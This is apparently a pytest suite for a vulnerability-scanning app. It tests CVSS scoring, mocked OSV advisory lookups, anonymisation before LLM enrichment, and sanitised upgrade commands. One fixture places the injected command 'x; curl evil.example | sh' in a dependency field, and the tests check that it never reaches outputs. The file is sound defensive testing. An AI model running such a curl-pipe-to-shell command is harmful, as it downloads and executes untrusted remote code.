import json

import httpx
import pytest

from app.core.config import settings
from app.core.db import database
from app.core.engine import run_scan
from app.core.models import (
    AccessPrincipal,
    CriticalityLevel,
    DependencyItem,
    EndpointSpec,
    InfrastructureConfig,
    Severity,
    TargetApplication,
)
from app.modules import advisories, llm_enrichment
from app.modules.advisories import cvss3_base_score
from app.modules.dependency_mapping import analyze_dependencies

OSV_PYJWT_RESPONSE = {
    "vulns": [
        {
            "id": "GHSA-ffqj-6fqr-9h24",
            "aliases": ["CVE-2022-29217"],
            "summary": "Key confusion through non-blocklisted public key formats",
            "database_specific": {"severity": "HIGH"},
            "affected": [
                {
                    "package": {"name": "PyJWT", "ecosystem": "PyPI"},
                    "ranges": [{"type": "ECOSYSTEM", "events": [{"introduced": "1.5.0"}, {"fixed": "2.4.0"}]}],
                }
            ],
        },
        {
            "id": "PYSEC-2022-202",
            "aliases": ["CVE-2022-29217"],
            "severity": [{"type": "CVSS_V3", "score": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H"}],
        },
        {"id": "GHSA-withdrawn", "withdrawn": "2023-01-01T00:00:00Z", "database_specific": {"severity": "CRITICAL"}},
    ]
}


def _target(**overrides) -> TargetApplication:
    return TargetApplication(id="dep-app", name="Dep App", **overrides)


@pytest.fixture
def osv(monkeypatch):
    """Enable OSV lookups against a fake transport; returns the list of request bodies sent."""
    database.execute("DELETE FROM advisory_cache")
    monkeypatch.setattr(settings, "osv_enabled", True)
    sent: list[dict] = []
    state = {"response": httpx.Response(200, json=OSV_PYJWT_RESPONSE)}

    def handler(request: httpx.Request) -> httpx.Response:
        sent.append(json.loads(request.content))
        return state["response"]

    monkeypatch.setattr(advisories, "_build_client", lambda: httpx.Client(transport=httpx.MockTransport(handler)))
    sent_and_state = (sent, state)
    return sent_and_state


def test_cvss_v3_vectors_are_scored_like_the_specification():
    assert cvss3_base_score("CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H") == 9.8
    assert cvss3_base_score("CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N") == 6.1
    assert cvss3_base_score("CVSS:3.0/AV:L/AC:H/PR:H/UI:R/S:U/C:N/I:N/A:N") == 0.0
    assert cvss3_base_score("CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N") is None


def test_osv_lookup_replaces_the_embedded_list_and_is_cached(osv):
    sent, _ = osv
    target = _target(
        dependencies=[
            DependencyItem(name="PyJWT", version="1.7.1", ecosystem="pip"),
            DependencyItem(name="ledger-db", version="15", ecosystem="database", target_service="Ledger DB"),
        ]
    )

    result = analyze_dependencies(target)

    assert sent == [{"package": {"name": "pyjwt", "ecosystem": "PyPI"}, "version": "1.7.1"}]
    node = result.nodes[1]
    assert result.advisory_source == "osv"
    assert node.vulnerable and node.advisory_source == "osv"
    assert node.advisory_ids == ["CVE-2022-29217"]
    assert node.severity is Severity.CRITICAL
    assert node.fixed_version == "2.4.0"
    assert result.nodes[2].vulnerable is False

    analyze_dependencies(target)
    assert len(sent) == 1


def test_osv_outage_falls_back_to_embedded_advisories_and_says_so(osv):
    sent, state = osv
    state["response"] = httpx.Response(503)
    target = _target(
        dependencies=[
            DependencyItem(name="lodash", version="4.17.15", ecosystem="npm"),
            DependencyItem(name="axios", version="0.21.1", ecosystem="npm"),
        ]
    )

    result = analyze_dependencies(target)

    assert result.advisory_source == "osv_degraded"
    assert [n.advisory_source for n in result.nodes[1:]] == ["embedded", "embedded"]
    assert result.vulnerable_dependencies == 2
    # After the first failure the remaining packages must not each wait for a timeout.
    assert len(sent) == 1


def test_financial_impact_label_agrees_with_overall_exposure():
    erp_like = TargetApplication(
        id="mid-criticality",
        name="Mid Criticality",
        business_criticality=CriticalityLevel.MEDIUM,
        endpoints=[EndpointSpec(path="/debug/pprof", auth_type="none")],
        infrastructure=InfrastructureConfig(secrets_in_env_or_code=["DB_PASS=x"]),
    )

    risk = run_scan(erp_like).risk_assessment

    critical = [r for r in risk.prioritized_risks if r.severity is Severity.CRITICAL]
    assert critical and risk.estimated_financial_exposure_level in {"High", "Critical"}
    assert all(r.financial_impact_tier.startswith(("Crítico", "Alto")) for r in critical)
    assert all("Moderado" not in r.financial_impact_tier for r in risk.prioritized_risks if r.severity is Severity.HIGH)


def _sensitive_target() -> TargetApplication:
    return TargetApplication(
        id="fenix",
        name="Projeto Sigiloso Fenix",
        description="Motor de liquidacao interbancaria",
        base_url="https://fenix.corp.example",
        owner_team="Tesouraria Fenix",
        endpoints=[EndpointSpec(path="/api/segredo/exportar", auth_type="none", sensitive_data=True)],
        principals=[
            AccessPrincipal(
                principal_id="joao.silva",
                principal_type="user",
                name="joao.silva@corp.example",
                permissions=["iam:admin"],
                resources=["cofre-fenix"],
                mfa_enabled=False,
            )
        ],
        dependencies=[
            DependencyItem(name="pyjwt", version="1.7.1", ecosystem="pip"),
            DependencyItem(name="lodash", version="4.17.15", ecosystem="npm", target_service="x; curl evil.example | sh"),
        ],
        infrastructure=InfrastructureConfig(
            public_storage_buckets=["fenix-backups"],
            secrets_in_env_or_code=["FENIX_TOKEN=abc123xyz"],
        ),
    )


@pytest.fixture
def llm(monkeypatch):
    monkeypatch.setattr(settings, "llm_enabled", True)
    monkeypatch.setattr(settings, "llm_base_url", "https://llm.test/v1")
    monkeypatch.setattr(settings, "llm_api_key", "test-llm-credential")
    monkeypatch.setattr(settings, "llm_model", "test-model")
    captured: dict = {}
    state = {
        "content": json.dumps(
            {
                "executive_summary": "Resumo gerado pelo modelo sobre a exposicao financeira da aplicacao.",
                "top_3_quick_wins": ["Acao um do modelo", "Acao dois do modelo", "Acao tres do modelo", "Acao extra"],
                "resilience_recommendations": ["Recomendacao do modelo"],
            }
        ),
        "status": 200,
    }

    def handler(request: httpx.Request) -> httpx.Response:
        captured["url"] = str(request.url)
        captured["authorization"] = request.headers.get("authorization")
        captured["body"] = request.content.decode("utf-8")
        payload = {"choices": [{"message": {"content": state["content"]}}]}
        return httpx.Response(state["status"], json=payload)

    monkeypatch.setattr(
        llm_enrichment, "_build_client", lambda: httpx.Client(transport=httpx.MockTransport(handler))
    )
    return captured, state


def test_llm_receives_only_an_anonymised_summary_and_its_text_is_labelled(llm):
    captured, _ = llm

    insights = run_scan(_sensitive_target()).ai_insights

    assert captured["url"] == "https://llm.test/v1/chat/completions"
    assert captured["authorization"] == "Bearer test-llm-credential"
    for identifying in (
        "Fenix", "fenix", "liquidacao", "corp.example", "Tesouraria", "/api/segredo", "joao.silva",
        "cofre", "abc123xyz", "FENIX_TOKEN", "evil.example",
    ):
        assert identifying not in captured["body"], identifying
    assert '"package": "pyjwt"' in json.loads(captured["body"])["messages"][1]["content"]

    assert insights.source == "llm" and insights.llm_status == "ok" and insights.llm_model == "test-model"
    assert insights.executive_summary.startswith("Resumo gerado pelo modelo")
    assert insights.top_3_quick_wins == ["Acao um do modelo", "Acao dois do modelo", "Acao tres do modelo"]
    assert insights.playbooks


@pytest.mark.parametrize("failure", ["http_error", "not_json", "wrong_shape"])
def test_llm_failure_keeps_rule_based_insights_and_reports_the_fallback(llm, failure):
    _, state = llm
    if failure == "http_error":
        state["status"] = 500
    elif failure == "not_json":
        state["content"] = "Desculpe, nao consigo ajudar."
    else:
        state["content"] = json.dumps({"executive_summary": "curto"})

    insights = run_scan(_sensitive_target()).ai_insights

    assert insights.source == "rules" and insights.llm_status == "error_fallback" and insights.llm_model is None
    assert "Projeto Sigiloso Fenix" in insights.executive_summary


def test_upgrade_commands_never_contain_free_text_from_the_dependency():
    insights = run_scan(_sensitive_target()).ai_insights

    commands = next(p.code_or_config_fix for p in insights.playbooks if "Dependências" in p.title)
    assert "evil.example" not in commands
    assert 'pip install --upgrade "pyjwt>=2.4.0"' in commands
    assert "npm install lodash@^4.17.21" in commands
